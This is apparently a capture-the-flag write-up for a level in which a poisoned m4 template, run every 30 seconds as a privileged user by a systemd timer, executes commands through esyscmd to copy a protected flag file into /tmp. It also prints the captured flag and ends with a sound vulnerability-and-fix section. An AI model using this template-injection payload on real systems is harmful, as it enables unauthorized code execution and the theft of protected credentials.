# Level04 → Level05

## Goal
Read `flag04`'s flag, which becomes the password for `level05`.

## 1. Recon
```
whoami && id
# uid=1005(level04) ... groups=...,987(babel),...   <-- member of group "babel"
cat README
# In the beginning was the Word.          (John 1:1 — theme: Babel / the "Word")
find / -user flag04 2>/dev/null
ls -la /var/lib/babel/
```
`/var/lib/babel/` holds:
```
output.conf            flag04:flag04   (not writable by me)
output.conf.bak        flag04:flag04
output.conf.sha256     flag04:flag04   (a checksum file, not the target)
templates/             drwxrwxr-x root babel   <-- group "babel" can write here
```
Key: I am in group `babel`, and `templates/` is group-`babel`-writable.

Note on the `.sha256`: it is only an *integrity* checksum for `output.conf`
(`<hash>  <path>` format). You cannot and should not "reverse" a SHA-256 — and
it is irrelevant here, because it protects `output.conf`, never `templates/`.

## 2. Read the mechanism: babel.sh
```
cat /opt/snowcrash/level04/babel.sh      # world-readable
```
The whole level is one line:
```bash
m4 "${TEMPLATE}" > "${OUTPUT_CONF}"      # TEMPLATE = templates/template.m4
```
`m4` is not a plain text substituter: it is a macro processor with
**command-execution builtins**:
- `syscmd(`cmd')`  — runs a shell command
- `esyscmd(`cmd')` — runs it and inserts its output
(m4 quoting: opening backtick `` ` ``, closing apostrophe `'`.)

So whoever runs `m4` on a template I control executes my commands.

## 3. Who runs it, as whom, how often
```
cat /etc/systemd/system/babel.service
# Type=oneshot
# User=flag04
# ExecStart=/opt/snowcrash/level04/babel.sh
cat /etc/systemd/system/babel.timer
# OnUnitActiveSec=30s   -> runs every 30 seconds
```
A systemd timer runs `babel.sh` **as flag04** every 30s → m4 executes my
template as flag04.

## 4. Drop the poisoned template
`templates/` is group-writable, so I can create/replace files there regardless
of their owner:
```
cat > /var/lib/babel/templates/template.m4 <<'EOF'
esyscmd(`cat /home/flag04/.flag > /tmp/f4.txt 2>&1; id >> /tmp/f4.txt; chmod 644 /tmp/f4.txt')
worker_processes 1;
EOF
```
The script's later validation (needs `^worker_processes`, >= 5 lines) does not
matter: `esyscmd` runs *during* m4 processing, before any validation.

## 5. The gotcha: a stale lock froze the service
After waiting, `/tmp/f4.txt` did not appear, yet `systemctl status
babel.service` showed `status=0/SUCCESS`, and `output.conf` had an **old
mtime** — the script was exiting early. Reason, in `babel.sh`:
```bash
acquire_lock() {
    exec 200>"${LOCK_FILE}"        # LOCK_FILE=/tmp/babel.lock
    if ! flock -n 200; then
        log "Another instance is running, aborting"
        exit 0                     # SUCCESS, but does nothing
    fi
}
```
`/tmp/babel.lock` was owned by **level04** (`-rw-rw-r-- level04 level04`), so
flag04 (group "other", read-only) could not **open it for writing** →
`exec 200>` failed → `flock` failed → the service aborted on every tick.

Fix: the lock file is mine, so I delete it; flag04 then recreates its own.
```
rm -f /tmp/babel.lock
```

## 6. Collect the flag
```
sleep 35
cat /tmp/f4.txt
# ne2searoevaevoem4ov4ar8ap
# uid=2004(flag04) ...          <-- proves execution as flag04
```

## 7. Confirm
```
ssh level05@<ip> -p 4242     # password = the flag below
```

## Flag
```
ne2searoevaevoem4ov4ar8ap
```

## Cleanup
```
rm -f /var/lib/babel/templates/template.m4
```

## Vulnerability & fix
A privileged scheduled job (`babel.service`, `User=flag04`, every 30s) runs
`m4` on a template located in a directory writable by an unprivileged group
(`/var/lib/babel/templates`, group `babel`). Because `m4` supports
`syscmd`/`esyscmd`, controlling the template yields arbitrary code execution as
flag04.

Fix:
- Never process attacker-writable input with an interpreter that can execute
  commands; if m4 must be used, run it with `--safer` to disable `syscmd`/
  `esyscmd`, or switch to a template engine with no shell escape.
- Keep template directories owned and writable only by the privileged account.
- The SHA-256 checksum gives a false sense of safety: it is attacker-updatable
  and covers the wrong file. Integrity checks only help when the attacker
  controls neither the data nor the checksum.

Lesson: read the whole script for the real sink (`m4`), confirm the trigger and
its privileges (systemd unit), and when an exploit silently "succeeds" but does
nothing, suspect an early-exit guard — here a lock file whose ownership blocked
the privileged service.
